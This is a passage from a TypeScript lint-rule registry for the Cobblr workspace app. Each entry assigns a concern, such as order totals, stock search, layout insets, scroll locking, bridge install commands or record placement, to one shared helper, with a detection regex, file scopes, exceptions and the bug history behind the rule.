    scope: ["web/src/features/digifab/**/*.tsx", "web/src/pages/DigifabPage.tsx", "web/src/pages/FloorManagerPage.tsx", "web/src/pages/MachineStationPage.tsx"],
    detect: /\{[^{}\n]*\.file_ref\b/,
    use: "jobDisplayName(job)",
  },
  {
    kind: "owns",
    id: "money:lines-total-names-unpriced-lines",
    what: "a total over order lines comes from totalOfLines, which counts the lines with no price",
    why: "a sales order summed a blank price as zero and showed Total $8.20 as complete while its invoice said the total was not recorded (#5826)",
    owner: "packages/platform-contract/src/money.ts",
    scope: ["modules/sales/src/**/*.ts", "modules/sales/src/**/*.tsx", "modules/purchases/src/**/*.ts", "web/src/pages/PurchasesPage.tsx", "web/src/features/purchases/**/*.tsx"],
    detect: /reduce\([^\n]*(?:unit_price|unit_cost)[^\n]*(?:\|\|\s*0\b|\?\?\s*0\b|:\s*0\))/,
    use: "totalOfLines(lines, currency) with linesTotalWords or linesTotalLabel, so a partial total says how many lines are unpriced",
    except: {
      "modules/sales/src/order-email.ts": "checks a parsed email's lines against its printed subtotal; every parsed line has a price, and a mismatch rejects the read",
      "modules/sales/src/cutover.ts": "compares loaded orders with the file they came from: both sides leave an unpriced line out and round once at the end, where a per-line rounding would show a difference nobody made",
    },
  },
  {
    kind: "owns",
    id: "stock:search-every-stocked-collection",
    what: "a search for stock to draw from or add to (a sales line, a build's component, what a build makes) covers every kind the workspace keeps stock in, from the scannable registry",
    why: "the sales line picker searched inventory:part alone, whose list is the default collection, so Home Inventory's records were never offered (#5825); Builds did the same with the kind passed as an argument, so its picker found nothing and naming a Home Inventory record made a twin (#5892)",
    owner: "packages/platform-contract/src/stock-search.ts",
    scope: ["modules/*/src/**/*.ts", "modules/*/src/**/*.tsx", "web/src/**/*.ts", "web/src/**/*.tsx"],
    detect: /entities\/inventory:part\?|searchEntities\(\s*"inventory:part"|entities\.list\(\s*[^,]+,\s*(?:"inventory:part"|PART)\s*,\s*\{\s*q\b/,
    use: "searchStock / stockNamed from @cobblr/platform-contract/stock-search, behind a module route (GET /modules/sales/stock, GET /modules/builds/stock)",
  },
  {
    kind: "owns",
    id: "records:a-stored-reference-is-shown-by-name",
    what: "a record a page holds by id (a run's input, a token's target, a row's subject) is shown as its live name, linked, and as words when it cannot be found; never the id or the first characters of it",
    why: "a build's as-built history read 2× 97ec267a, the start of the blank's record id, while the recipe above named the same record (#5977); the QR tokens page did the same with the stored kind beside it",
    owner: "packages/platform-contract/src/record-subjects.ts",
    scope: ["modules/*/src/**/*.tsx", "web/src/**/*.tsx", "packages/platform-web/src/**/*.tsx"],
    detect: /\b\w*_id\.slice\(\s*0\s*,\s*\d+\s*\)/,
    use: "nameRecords from @cobblr/platform-contract/record-subjects on the server (it attaches { title, href }), or EntityChip from @cobblr/platform-web on the page",
    except: {
      "modules/builds/src/ui/Inspection.tsx": "a finished batch is called by its batch number, the first eight characters of its work order, which is also the name of the placed batch's stock record (placement.ts); the line links to the batch",
    },
  },
  {
    kind: "owns",
    id: "stock:quantity-precision-from-its-unit",
    what: "how many of a stocked record a field takes, whole for a counted unit and to a thousandth for a measured one, decided by the record's unit",
    why: "a build's component field floored what was typed with Math.max(1, n || 1), so 0.5 m of vinyl became 1 m on blur and a 0.1 m recipe was saved as 1 m, ten times the stock (#5962)",
    owner: "packages/platform-web/src/QuantityField.tsx",
    scope: ["modules/*/src/**/*.tsx", "web/src/**/*.tsx"],
    detect: /Math\.max\(\s*1\s*,\s*(?:Math\.(?:floor|round)\()?\s*n\s*\|\|\s*1\s*\)/,
    use: "QuantityField with the record's unit (StockOption.unit) for an amount of stock; NumberField min={1} integer for a count of builds, runs or intervals, whose min already holds the floor",
    except: {},
  },
  {
    kind: "owns",
    id: "modules:an-app-that-is-off-offers-its-remedy",
    what: "the one refusal for an app that is off, which carries the switch for an owner or admin and the ask for anyone else",
    why: "Sales wrote its own sentence for Builds being off, so the owner met 'turn it on in Configuration → Modules' and a Close button, with the order's shortage left to find again (#5865)",
    owner: "api/src/modules/mount.ts",
    scope: ["modules/*/src/**/*.ts", "modules/*/src/**/*.tsx"],
    detect: /Configuration → Modules|(?:turn|switch) it on (?:under|in) Configuration/i,
    use: "pass the door's refusal on as { error: { code: \"module_not_enabled\", module } } from a module route; the platform adds the blocked remedy (explainModuleOff)",
    except: {
      "modules/core-ai/src/basics-catalog.ts": "the assistant's guide to the product says where apps are turned on; it is help text, not a refusal",
    },
  },
  {
    kind: "owns",
    id: "records:one-deletion-image",
    what: "one private before-image store for every record deletion",
    why: "a delete kept only by an assistant ledger cannot be undone when a person deletes the same record in the app",
    owner: "api/src/platform/deleted-records.ts", scope: ["api/src/platform/**/*.ts", "modules/*/src/**/*.ts"],
    detect: /(?:insertInto\(["'](?:deleted_records|\w+_deleted)["']|insert into deleted_records)/,
    use: "platform().deletedRecords.keep or capture, with the kind's snapshot and restore writer",
  },
  {
    kind: "requires-prop",
    id: "photos:host-editor",
    what: "the workspace shell supplies its shared record photo editor and location picker to module pages",
    why: "a module photo field cannot reach the shared web picker without the host component, and a module that chose a place drew its own flat <select> of locations instead (#6438)",
    component: "PlatformWebProvider",
    required: ["recordPhoto", "locationPicker", "locationChips"],
    // The one provider, mounted by the shell and by the Station (#4640).
    scope: ["web/src/WorkspacePlatformWeb.tsx"],
  },
  {
    kind: "owns",
    id: "locations:the-open-space",
    what: "which room or container a floor-plan page has open: the address's `space`, read and set only through useSelectedSpace (web/src/components/placeItems/useSelectedSpace.ts)",
    why:
      "the Floor Plan tab kept its room in its own state and Place items read the address, so the button between them carried nothing " +
      "and a person who had just drawn the Garage landed on the Bathroom's empty plan (#4557)",
    owner: "web/src/components/placeItems/useSelectedSpace.ts",
    scope: ["web/src/**/*.tsx", "web/src/**/*.ts"],
    detect: /\.get\(\s*["']space["']\s*\)|\.set\(\s*["']space["']/,
    use: "useSelectedSpace(items) for the open space and its setter; placeItemsHref / floorPlanHref to link to a page with one open.",
  },
  {
    kind: "owns",
    id: "chrome:hover-reveal-pressable",
    what: "whether actions revealed on hover take a press: the .hover-reveal class in web/src/index.css, which hides them unpressable only where there is hover",
    why:
      "the workspace switcher added pointer-events-none beside hover-reveal: on a phone, with no hover, its members, rename and star " +
      "showed and every tap went to the row under them, so a newcomer could not reach the invite (#7930)",
    owner: "web/src/index.css",
    scope: ["web/src/**/*.tsx", "packages/platform-web/src/**/*.tsx", "modules/*/src/ui/**/*.tsx"],
    detect: /hover-reveal[^"`]*\bpointer-events-none\b|\bpointer-events-none\b[^"`]*hover-reveal/,
    use: "hover-reveal alone: it is unpressable while hidden on a device with hover, and pressable wherever it shows.",
  },
  {
    kind: "owns",
    id: "browser:random-id",
    what: "a random id made in the browser: randomId() from @cobblr/platform-contract/random-id (packages/platform-contract/src/random-id.ts)",
    why:
      "crypto.randomUUID exists only on HTTPS or localhost, so a record page that called it on mount crashed with " +
      "\"crypto.randomUUID is not a function\" for anyone opening Cobblr over plain http on a LAN address (#5293)",
    owner: "packages/platform-contract/src/random-id.ts",
    scope: ["web/src/**/*.tsx", "web/src/**/*.ts", "packages/platform-web/src/**/*.tsx", "packages/platform-web/src/**/*.ts", "modules/*/src/ui/**/*.tsx", "modules/*/src/ui/**/*.ts"],
    detect: /crypto\.randomUUID\b/,
    use: "randomId() from @cobblr/platform-contract/random-id: the same v4 UUID, backed by crypto.getRandomValues where randomUUID is missing.",
  },
  {
    kind: "owns",
    id: "fields:choice-picker",
    what: "a field's list of values that grows when someone types a new one: ChoiceCombobox in packages/platform-web/src/ChoiceCombobox.tsx (bound to a field by ChoiceField)",
    why:
      "every dropdown grew its own \"+ add new…\" option, a second box to type into and a separate \"which one\" box under it; " +
      "five copies behaved five ways and none offered what had already been typed on other records (#4516)",
    owner: "packages/platform-web/src/ChoiceCombobox.tsx",
    scope: ["web/src/**/*.tsx", "packages/platform-web/src/**/*.tsx", "modules/*/src/ui/**/*.tsx"],
    detect: /<option[^>]*>\s*[+＋]\s*[Aa]dd new|value="__add__"|"__new_choice__"|>\s*New \{?[a-zA-Z.()]*\}?…<\/option>/,
    use: "ChoiceField for a field def (it offers the used values and learns a new one, undoably), or ChoiceCombobox for a plain list. Typing a value not on the list IS adding it; there is no add row.",
  },
  {
    kind: "owns",
    id: "services:who-has-to-say-yes",
    what: "deciding whether a service job may start without a person, from the capability's declared effect and the door it came in by: serviceConsent / serviceRunsUnconfirmed in packages/platform-contract/src/service-consent.ts",
    why:
      "the one standing rule about the physical world (a print never starts without a person's yes) lived only in client dialogs, " +
      "and a door that decides for itself (the chat, the MCP route, a wire, module code) is where a print starts on Auto (#4034)",
    owner: "packages/platform-contract/src/service-consent.ts",
    scope: ["api/src/**/*.ts", "modules/*/src/**/*.ts", "packages/*/src/**/*.ts"],
    // A comparison against an effect value, the shape every hand-rolled copy
    // of the rule takes. A declaration (effect: "physical") is not a decision.
    detect: /(?:effect|\.effect)\s*[!=]==?\s*["'](?:physical|spends|writes)["']|["'](?:physical|spends|writes)["']\s*[!=]==?\s*\w*[eE]ffect\b|case\s+["'](?:physical|spends)["']\s*:/,
    use: "serviceConsent(effect, door, { writeMode, policy, wireRuns }) from @cobblr/platform-contract/service-consent",
  },
  {
    kind: "owns",
    id: "purchases:receiving-an-order",
    what: "receiving an order's lines and telling the stock and spend wires: receiveOrderLines in modules/purchases/src/receive.ts, the one emitter of purchases.order_item.received",
    why:
      "two doors received an order each their own way: 'Mark arrived' sent qty where the stock wire reads delta, so no stock was added, " +
      "and nothing stamped a line received, so an order that arrived twice added its stock twice (#4115)",
    owner: "modules/purchases/src/receive.ts",
    scope: ["api/src/**/*.ts", "modules/*/src/**/*.ts"],
    detect: /emit\(\s*["']purchases\.order_item\.received["']/,
    use: "receiveOrderLines(db, orgId, orderId, receivedOn) from modules/purchases/src/receive.ts",
    except: {
      "api/src/platform/a-failed-durable-wire-leaves-receiving-pending.test.ts": "Exercises the real event bus with receipt payloads to verify failure and acknowledgement behavior; it never receives an order.",
    },
  },
  {
    kind: "owns",
    id: "counters:what-a-record-counts",
    what: "the counters a kind keeps and one record's reading of them (a module's own EntityWriter.counters plus every number field with the usage role): countersFor / readCounters in api/src/platform/counters.ts, reached as platform().entities.countersFor / readCounters",
    why:
      "the schedule form's choices and the schedule's due reading each asked the writer for its counters, so a counter from a field " +
      "could be offered and never read, or read and never offered, and only machines could be serviced by use (#4174)",
    owner: "api/src/platform/counters.ts",
    scope: ["api/src/**/*.ts", "modules/*/src/**/*.ts"],
    // Reaching into a writer's own counters: the declaration inside a module's
    // writer (counters: { defs: ...) is not a read.
    detect: /\.counters\??\.(?:defs|read)\b/,
    use: "platform().entities.countersFor(orgId, kind) and platform().entities.readCounters(orgId, kind, id)",
  },
  {
    kind: "owns",
    id: "network:is-this-a-home-address",
    what: "deciding whether an address is on the person's own network (and so needs a bridge from a hosted Cobblr): addressReach / needsBridge in packages/platform-contract/src/address-reach.ts",
    why:
      "two address forms each carried a copy of the rule and the rest had none, so Part-DB, Homebox and a sync connection said nothing " +
      "about 192.168.1.50 until the import failed; the copies also missed the tailnet range the hosted egress guard blocks (#3904)",
    owner: "packages/platform-contract/src/address-reach.ts",
    scope: ["web/src/**/*.tsx", "web/src/**/*.ts", "packages/platform-web/src/**/*.tsx", "packages/platform-web/src/**/*.ts", "modules/*/src/ui/**/*.tsx", "modules/*/src/ui/**/*.ts"],
    // The shapes a rule takes in code, never an example address in a
    // placeholder: a comparison with 168, an escaped 192\.168 in a regex, a
    // .local suffix test, or a named copy.
    detect: /===\s*168\b|192\\\.168|\.endsWith\(\s*["']\.local["']\s*\)|function\s+looksLike(?:Lan|Local)/,
    use: "addressReach(raw) or needsBridge(raw, { hosted }) from @cobblr/platform-contract/address-reach, and <HomeNetworkHint> in a form",
  },
  {
    kind: "owns",
    id: "layout:safe-area-tokens",
    what: "the screen's safe area (the status bar, the Dynamic Island, the home bar): read once, in packages/platform-web/src/floating-chrome.css, as --inset-top / --inset-bottom / --inset-left / --inset-right, --safe-top (what is left below the reserved top bars) and --top-edge",
    why:
      "the update notice became a bar that reserves the top and was drawn from the screen's edge, under the clock and the Dynamic Island, " +
      "while the header and every sheet padded env(safe-area-inset-top) themselves; under a bar that already took the inset they would have paid it twice (#6550)",
    owner: "packages/platform-web/src/floating-chrome.css",
    scope: ["web/src/**/*.tsx", "web/src/**/*.ts", "web/src/**/*.css", "packages/platform-web/src/**/*.tsx", "packages/platform-web/src/**/*.ts", "modules/*/src/ui/**/*.tsx"],
    detect: /env\(\s*safe-area-inset-/,
    use: "var(--safe-top) under the top bars (a header, an overlay, a sheet), var(--top-edge) from the screen's top, var(--inset-bottom) at the foot; a bar at an edge is a FloatingChrome, which pays the inset itself",
  },
  {
    kind: "owns",
    id: "layout:room-under-header",
    what: "the height a viewport-sticky column has under the app header: .fill-under-header in web/src/index.css, which leaves out the header, a --sticky-gap above and below, the home bar (--inset-bottom) and the bottom dock (--bottom-chrome-height)",
    why:
      "the Configuration sidebar wrote its own max-h-[calc(100dvh-var(--app-header-bottom)-2rem)], which knew the header and not the home bar or the dock, " +
      "so on an iPhone on its side its last row (Email) sat over the 21 px home bar (#6800)",
    owner: "web/src/index.css",
    scope: ["web/src/**/*.tsx", "web/src/**/*.ts", "packages/platform-web/src/**/*.tsx", "packages/platform-web/src/**/*.ts", "modules/*/src/ui/**/*.tsx"],
    detect: /100dvh\s*-\s*var\(--app-header-bottom/,
    use: "the fill-under-header class (with sticky-under-header and a [--sticky-gap:…] for a breath), never a calc of 100dvh under the header of your own",
  },
  {
    kind: "owns",
    id: "stock:one-stepper",
    what: "the control that changes how much of a thing there is: StockStepper in packages/platform-web/src/StockStepper.tsx, which steps a counted thing by one and has a measured one (kg, m, L) typed as what was used",
    why:
      "each surface had its own −/+, so after a spool's page learned to take grams the parts wall's tile still took a whole kilogram " +
      "off a spool per tap (#4030)",
    owner: "packages/platform-web/src/StockStepper.tsx",
    scope: ["web/src/**/*.tsx", "packages/platform-web/src/**/*.tsx", "modules/*/src/ui/**/*.tsx"],
    detect: /aria-label=(?:"(?:Decrease|Increase) quantity"|\{`One (?:fewer|more) )/,
    also: /stockAdjust|adjustStock|stock-adjust|onStep\b/,
    use: "<StockStepper qty={qty} unit={unit} label={name} onStep={(delta) => …} /> (or QtyStepper, which mounts it)",
  },
  {
    kind: "owns",
    id: "layout:sticky-bottom-bar",
    what: "a row pinned to the bottom of the screen while a page scrolls: StickyBottomBar in packages/platform-web/src/StickyBottomBar.tsx, which reserves its own height as the page's scroll padding",
    why:
      "a bar pinned with sticky bottom-0 sits over whatever scrolls beneath it, so a record's last field, or one focused with the " +
      "phone's keyboard up, was hidden under Duplicate · Move · Delete (#3990)",
    owner: "packages/platform-web/src/StickyBottomBar.tsx",
    scope: ["web/src/**/*.tsx", "packages/platform-web/src/**/*.tsx", "modules/*/src/ui/**/*.tsx"],
    detect: /\bsticky\s+bottom-0\b|\bbottom-0\s+sticky\b/,
    use: "<StickyBottomBar className=\"…\">actions</StickyBottomBar>",
  },
  {
    kind: "owns",
    id: "input:drag-saves-once",
    what: "a control whose value moves while dragged (a colour swatch, a slider): DragInput in packages/platform-web/src/DragInput.tsx, which previews every tick and commits once on release",
    why:
      "the browser fires input on every tick of a drag and React's onChange is that event, so the record's colour field saved about " +
      "86 times in one minute on one filament, each with its own activity row (#3942); the digifab sensitivity slider did the same",
    owner: "packages/platform-web/src/DragInput.tsx",
    scope: ["web/src/**/*.tsx", "packages/platform-web/src/**/*.tsx", "modules/*/src/ui/**/*.tsx"],
    detect: /(?<!\[)\btype=["'](?:color|range)["']/,
    use: "<DragInput control=\"color\" | \"range\" value onPreview onCommit />: onPreview for the live look, onCommit for the save",
  },
  {
    kind: "owns",
    id: "bridge:the-install-command",
    what: "the copy-ready command that installs a tunnel bridge (docker run and compose): bridgeInstallCommands in packages/platform-contract/src/edge-channel.ts",
    why:
      "two setup screens each hand-built the same install, so a line added to one (the host's name, so a bridge is not listed " +
      "as a container id) would have missed the other (#3904)",
    owner: "packages/platform-contract/src/edge-channel.ts",
    scope: ["web/src/**/*.tsx", "web/src/**/*.ts", "packages/platform-web/src/**/*.tsx", "packages/platform-web/src/**/*.ts", "modules/*/src/**/*.ts", "modules/*/src/**/*.tsx", "api/src/**/*.ts"],
    detect: /BRIDGE_RELAY_TOKEN[=:]/,
    use: "bridgeInstallCommands({ relayUrl, token, bridgeId }) from @cobblr/platform-contract/edge-channel",
  },
  {
    kind: "owns",
    id: "bridge:a-call-to-a-lan-service",
    what: "a fetch-shaped call a bridge performs on its own network: platform().edge.fetch (fetchViaEdge in api/src/platform/edge.ts)",
    why:
      "four modules each built their own source call on edge.send, each with its own body, headers and retry rules, and two " +
      "retried on an error text the kernel had reworded, so the retry never fired (#4034 S3a)",
    owner: "api/src/platform/edge.ts",
    scope: ["modules/*/src/**/*.ts", "api/src/**/*.ts"],
    detect: /\bsource:\s*\{\s*baseUrl\b/,
    use: "platform().edge.fetch(key, { baseUrl, path, method, headers, body, timeoutMs, lane }), which returns a Response",
  },
  {
    kind: "owns",
    id: "bridge:tells-offline-from-no-answer",
    what: "telling 'no bridge' from 'the bridge did not answer': the EdgeOffline and EdgeTimeout types in @cobblr/platform-contract",
    why:
      "the AI transits matched an edge error's words (/no edge device|edge disconnected/), the kernel reworded the message, and " +
      "a bridge's poll gap became a hard AI failure with nothing to show why (#4034 S3a)",
    owner: "packages/platform-contract/src/edge.ts",
    scope: ["modules/*/src/**/*.ts", "api/src/**/*.ts", "web/src/**/*.ts", "web/src/**/*.tsx"],
    detect: /no edge device|edge disconnected|edge channel gone/i,
    use: "catch (e) { if (e instanceof EdgeOffline) … } from @cobblr/platform-contract",
  },
  {
    kind: "owns",
    id: "overlay:holds-the-page-still",
    what: "stopping the page scrolling behind an overlay: lockPageScroll / useLockPageScroll in packages/platform-web/src/scrollLock.ts",
    why:
      "html, body and #root are full height, so a menu that locked overflow on both <html> and <body> made the page one screen " +
      "long and threw it to the top on every open, drawing the menu offscreen (#3718); five overlays each locked it by hand",
    owner: "packages/platform-web/src/scrollLock.ts",
    scope: ["web/src/**/*.tsx", "web/src/**/*.ts", "packages/platform-web/src/**/*.tsx", "packages/platform-web/src/**/*.ts", "modules/*/src/ui/**/*.tsx"],
    detect: /(?:document\.body|document\.documentElement|\bhtml|\bbody)\.style\.overflow\s*=/,
    use: "useLockPageScroll(open), or lockPageScroll() and call what it returns",
    except: {
      "packages/platform-web/src/scrollLock.test.ts": "the lock's own test sets the page's starting state before it locks",
    },
  },
  {
    kind: "owns",
    id: "placement:keys-are-canonical",
    what:
      "where a record is: platform().placement (place / remove / containerOf / contents in api/src/index.ts), which stores and " +
      "reads every placement under the record's base kind, whatever spelling the caller holds",
    why:
      "a record placed as inventory:part and moved by the assistant as home-inventory:item got a second row, so the same desk fan " +
      "was in the Bedroom and the Garage at once and a lookup with the other spelling found neither (#3663)",
    owner: "api/src/index.ts",
    scope: ["api/src/**/*.ts", "modules/*/src/**/*.ts"],
    detect: /core_placement_placements/,
    use: "platform().placement.place / remove / containerOf / contents, never the table",
    except: {
      "api/src/platform/record-access-sql.ts":
        "names the table's column in the row policy that hides where a kept record is; it reads and writes no placement",
      "api/src/platform/a-kept-subject-never-changes-what-you-paid.test.ts":
        "plants placement rows to prove that policy hides the kept one, on a database with no seam in front of it",
      "api/src/platform/take-back-rules.ts":
        "names the table to judge rows a take-back has already found by the record's id, under any kind: it reads, never writes or keys by a kind",
      "api/src/platform/placement-compare.ts":
        "the placement seam's atomic compare-and-write helper, called only after api/src/index.ts canonicalizes both refs",
      "api/src/platform/migrate-location-to-placement.ts":
        "the location trigger: it writes under its own table's kind, which is the base kind, the key the kernel reads by",
      "modules/core-placement/src/heal-instance-kinds.ts":
        "the one-shot heal that folds rows stored under a collection's kind onto the base kind (retires by its DONE WHEN)",
      "api/src/routes/test-support.ts":
        "the test-only door that plants a row as it was stored before the fix, so the heal's test has one to fold",
      "api/src/platform/heal-placement-loops.ts":
        "the one-shot heal that finds chains coming back to themselves, which needs every row at once; it only reads, and takes a thing out through platform().placement.remove (retires by its DONE WHEN)",
      "api/src/platform/heal-dangling-places.ts":
        "the one-shot heal that FINDS placements whose place no longer exists, a question the seam cannot ask without the place's " +
        "id; it only reads, and takes each thing out through platform().placement.remove (retires by its DONE WHEN)",
    },
  },
  {
    kind: "owns",
    id: "consumption:how-full-and-what-is-left",
    what:
      "how full a consumable is and what is left of it: consumptionGauge / remainingOf / amountPct in " +
      "@cobblr/platform-contract/consumption-gauge, which only ever divide two amounts in one unit",
    why:
      "the Consumption panel divided a count in skeins by the length of one skein in metres and printed \"2 skein left · of 200 " +
      "skein · 1%\" for two full skeins (#3648), and the assistant, reading the record's fields itself, said 200 m left of a skein " +
      "the page showed at 160 m (#3651)",
    owner: "packages/platform-contract/src/consumption-gauge.ts",
    scope: [
      "modules/inventory/src/ui/PartDetailPage.tsx",
      "modules/inventory/src/ui/PartsListPage.tsx",
      "modules/inventory/src/ui/consumption/perUnit.ts",
      "modules/inventory/src/api/resolvers.ts",
      "modules/inventory/src/api/parts.ts",
      "web/src/pages/Dashboard.tsx",
    ],
    // Something divided by a capacity: the shape every hand-rolled gauge had.
    // A comment's `//` does not count: the slash must not follow another.
    detect: /[^/*]\/\s*\(?\s*[\w.?]*[cC]apacity\b/,
    use: "consumptionGauge(item, units.lens) for a gauge, remainingOf(...) for what is left, from @cobblr/platform-contract/consumption-gauge",
  },
  {
    kind: "owns",
    id: "community:the-places-to-ask",
    what:
      "the community places a deployment offers (its Discord invite, forum, issue tracker, docs), as every menu and the " +
      "feedback widget show them: CommunityLinks in web/src/components/CommunityLinks.tsx, shown exactly when the server lists them",
    why:
      "the account menu, the phone menu and the feedback widget each read the list their own way, and the hosted app's " +
      "Discord ended up reachable only under the feedback widget and from no phone menu at all",
    owner: "web/src/components/CommunityLinks.tsx",
    scope: ["web/src/**/*.{ts,tsx}"],
    // A surface reading the places for itself.
    detect: /communityLinksFor\(|\.discord_invite_url\b|\.community_links\b/,
    use: "<CommunityLinks user={user} itemClassName=... heading=... /> from web/src/components/CommunityLinks.tsx",
    except: {
      "web/src/lib/community-links.ts": "the reader itself, which CommunityLinks calls",
      "web/src/lib/community-links.test.ts": "the reader's own test",
    },
  },
  {
    kind: "owns",
    id: "tiles:the-wall-grid",
    what:
      "the grid a wall of photo tiles sits in (galleries, card walls, the vending wall): TILE_GRID in " +
      "packages/platform-web/src/EntityTile.tsx, two across on a phone and ~180px slots above that",
    why:
      "each wall picked its own columns, so a desktop vending wall ran five tiles at ~370px while the machines wall ran " +
      "five fixed columns, and a fix to one never reached the others",
    owner: "packages/platform-web/src/EntityTile.tsx",
    scope: ["web/src/**/*.tsx", "modules/*/src/ui/**/*.tsx"],
    // A tile wall choosing its own columns.
    detect: /lg:grid-cols-5|repeat\(auto-fill,\s*minmax\(/,
    also: /<EntityTile\b|<VendingTile\b|<GalleryTile\b/,
    use: "<div className={TILE_GRID}> from @cobblr/platform-web",
  },
  {
    kind: "owns",
    id: "views:a-views-records",
    what:
      "reading a saved view's records in the web app: useViewData in web/src/lib/useViewData.ts, which carries the server's total " +
      "and offers later pages; saved tables page from the first read, summaries read every record",
    why:
      "each surface fetched a view its own way and counted what arrived: a board read \"50 3D printers\" of 56 and dropped a " +
      "column, a dashboard card counted a 500-row sample, an app's count stopped at 500 and its list at 100",
    owner: "web/src/lib/useViewData.ts",
    scope: ["web/src/**/*.{ts,tsx}"],
    // A surface fetching a view's data for itself.
    detect: /\bapi\.viewData\(/,
    use: "const data = useViewData(slug, viewId, kind, { view }) from web/src/lib/useViewData.ts; show data.total, place <ViewMore data={data} />",
  },
  {
    kind: "owns",
    id: "fields:a-collections-presentation",
    what:
      "how a collection presents its native fields (relabels, hides): useFieldPresentation in " +
      "packages/platform-web/src/field-presentation.tsx, which says `failed` rather than `nothing configured`, and the " +
      "PresentationGate an item's fields wait behind",
    why:
      "three copies of the reader (web, inventory, projects) drifted; two read a failed request as no overrides and cached it, " +
      "so the same Home Inventory lamp showed Min qty, Cost and Supplier URL through Locations and Paid and Make / brand " +
      "through its own list (#3645)",
    owner: "packages/platform-web/src/field-presentation.tsx",
    scope: ["web/src/**/*.{ts,tsx}", "modules/*/src/ui/**/*.{ts,tsx}"],
    // A presentation read of its own: a query over the overrides endpoint.
    detect: /queryKey:\s*\[\s*"native-field-overrides"|native-field-overrides\?kind=/,
    use: "useFieldPresentation(kind) from @cobblr/platform-web, and PresentationGate around an item's fields",
    except: {
      "web/src/pages/PresentationPage.tsx": "the settings page that EDITS a collection's overrides, not a surface that draws an item's fields",
      "web/src/pages/an-items-page-is-the-same-however-you-got-there.test.tsx": "the test's stand-in for the host's API (App.tsx's listNativeFieldOverrides), fetched as the host does",
    },
  },
  {
    kind: "owns",
    id: "views:a-rows-group",
    what:
      "which group a saved-view row belongs in: groupKeyOf / groupRows in web/src/lib/view-group-key.ts, for the full view's " +
      "renderers and the dashboard's preview of it alike",
    why:
      "the dashboard preview read fields[group_by] itself, which knows neither the reserved location key (a row's room) nor " +
      "the metadata a bundle's fields live under, so it told somebody to set a location on a lamp the full By room view, one " +
      "click away, grouped under its room (#3588); the full view had already been through the same two misreadings (#3341, #3391)",
    owner: "web/src/lib/view-group-key.ts",
    // The surfaces that group SAVED-VIEW rows. The module list pages (parts,
    // projects, assets, machines) group their own record shapes, not view rows,
    // and are a different affordance.
    scope: ["web/src/pages/Dashboard.tsx", "web/src/pages/ViewsPage.tsx"],
    // A row's group read straight off its fields by the view's group_by.
    detect: /\bfields\??\.?\[\s*(groupBy|group_by|view\.config)/,
    use: "groupRows(rows, groupBy, areaOf) (or groupKeyOf for one row) from web/src/lib/view-group-key.ts, with useAreaResolver",
  },
  {
    kind: "owns",
    id: "bundle:table-vocabulary",
    what:
      "the words a bundle's table routes with: the table's own PLUS the manifest's, deduped, through bundleTableWords, " +
      "never either list alone",
    why:
      "this drifted three times in three places. The scan offer merged both lists while the install wrote the table's alone, " +
      "so an installed Groceries knew 40 words where the offer knew 150; then a test built its tables the same short way and " +
      "pinned six answers the real router does not give, one of them the opposite of a change (#3219) that had shipped on " +
      "purpose, and stayed green because it could not see the words the change added (#3217)",
    owner: "packages/platform-contract/src/bundle-words.ts",
    // The readers that BUILD a table from a bundle manifest. A reader of an
    // already-built menu entry (the matchmaker, the resolver, the bench) inherits
    // the product's words and is correctly not here. Scope is explicit, which is
    // this registry's stated limit: a NEW file that reads bundles/*.json the
    // short way is not covered until it is listed.
    // modules/core-scan/src/services/sample-drink-routes-to-groceries.test.ts is
    // already right and is left out only because its one copy reads an object
    // bundleTableWords built, which the per-line detect cannot tell apart.
    scope: [
      "api/src/lib/flagship-bundles.ts",
      "api/src/routes/bundles.ts",
      "web/src/lib/suggest-featured.ts",
      "packages/platform-contract/src/table-fit.test.ts",
      "modules/core-ai/src/move-into-list.test.ts",
      "modules/core-scan/src/services/seasoning-routes-to-groceries.test.ts",
    ],
    // A table or instance config whose words are copied straight off another
    // object: the shape every one of the three drifts had.
    detect: /\bscan_keywords\s*:\s*[A-Za-z_$][\w$]*\.scan_keywords\b/,
    use: "bundleTableWords(instance.scan_keywords, manifest.scan_keywords) from @cobblr/platform-contract/bundle-words",
  },
  {
    kind: "owns",
    id: "scan:where-a-row-is-headed",
    what:
      "the question 'which table is this row headed to, and does the workspace have a better one': answered once by the resolver " +
      "(scanDestination / scanBetterTable over the router's rule in table-fit.ts), never re-derived on a surface",
    why:
      "the destination nudge was a third opinion outside the resolver, a one-whole-word rule with no plausibility floor and no " +
      "category, read from four places: every product whose brand is a fruit was offered Groceries (Apple iPhone, Orange SIM, " +
      "a Raspberry Pi board), and File all moved a person's chosen table by default (#3136). The doubt lint (#3058) owns 'is this " +
      "row ready and what is wrong'; this row owns 'where is it headed'; the next gap is a third question nobody has named",
    owner: "packages/platform-contract/src/scan-triage.ts",
    scope: [
      "packages/platform-contract/src/destination-label.ts",
      "web/src/pages/ScanPage.tsx",
      "web/src/pages/ScanInboxCard.tsx",
      "web/src/pages/ScanPhoneRow.tsx",
      "web/src/pages/ScanItemScreen.tsx",
      "web/src/pages/scanFileAll.ts",
      "web/src/lib/scanCombine.ts",
      "web/src/lib/scanResolverTables.ts",
    ],
    // The router's fit rule asked directly, or a table's declared words
    // matched by hand against an item's words (the old nudge's shape).
    detect: /\b(rankFits|bestFit|betterDestination)\s*\(|\b(scan_keywords|keywords)\b[^\n]*\.(some|includes|find)\s*\(/,
    use: "scanRowState(row, { tables }).destination (replaced / offered) on a pending row, scanBetterTable(item, kind, tables) on a filed one; tables from web/src/lib/scanResolverTables.ts",
  },
  {
    kind: "owns",
    id: "identity:how-a-title-reads",
    what:
      "how a titled work's title READS for the person asking: composed once by the kernel for every served entity (served-title.ts, " +
      "from the request's actor) and by the scan inbox's withTitle for its rows; the web reads a served row as served",
    why:
      "the inbox composed its rows with the person's title preference while a filed record showed the stored name, so an item " +
      "page, a search result and the assistant each read the same book differently from the inbox (#3061). Two formatters " +
      "agreeing today drift next quarter, so a second call to the formatter outside the two composers is refused",
    owner: "api/src/platform/served-title.ts",
    scope: [
      "modules/core-scan/src/api/organize.ts",
      "modules/core-scan/src/api/duplicates.ts",
      "modules/core-search/src/api/index.ts",
      "modules/core-ai/src/api/chat.ts",
      "packages/workspace-tools/src/tool-kit.ts",
      "packages/workspace-tools/src/tools/*.ts",
      "api/src/routes/platform.ts",
      "api/src/platform/entities.ts",
      "web/src/pages/ScanPage.tsx",
      "web/src/pages/ScanInboxCard.tsx",
      "web/src/pages/ScanItemScreen.tsx",
      "web/src/pages/ScanPhoneRow.tsx",
      "web/src/pages/RecordsPage.tsx",
      "web/src/components/SearchBar.tsx",
    ],
